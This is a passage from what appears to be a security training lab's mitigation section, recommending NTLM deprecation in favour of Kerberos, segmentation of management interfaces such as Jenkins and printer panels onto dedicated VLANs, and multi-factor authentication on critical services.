- Working toward NTLM deprecation where possible. Microsoft has begun the process of deprecating NTLM in favour of Kerberos, and organisations should plan their migration accordingly.

## Network Segmentation and Access Control

Many of the techniques in this room were possible because services were accessible from parts of the network where they didn't need to be. General network-level mitigations include:

- Segmenting the network so that management interfaces (printer admin panels, Jenkins dashboards, Git servers) are only accessible from dedicated management VLANs.
- Restricting access to internal services that do not need to be broadly available. A Jenkins instance used by the development team should not be reachable from the general corporate network.
- Enforcing multi-factor authentication (MFA) on internet-facing services and critical internal services such as VPN portals, email, and remote access gateways. MFA significantly reduces the impact of a breached password as the credential alone is no longer sufficient to authenticate.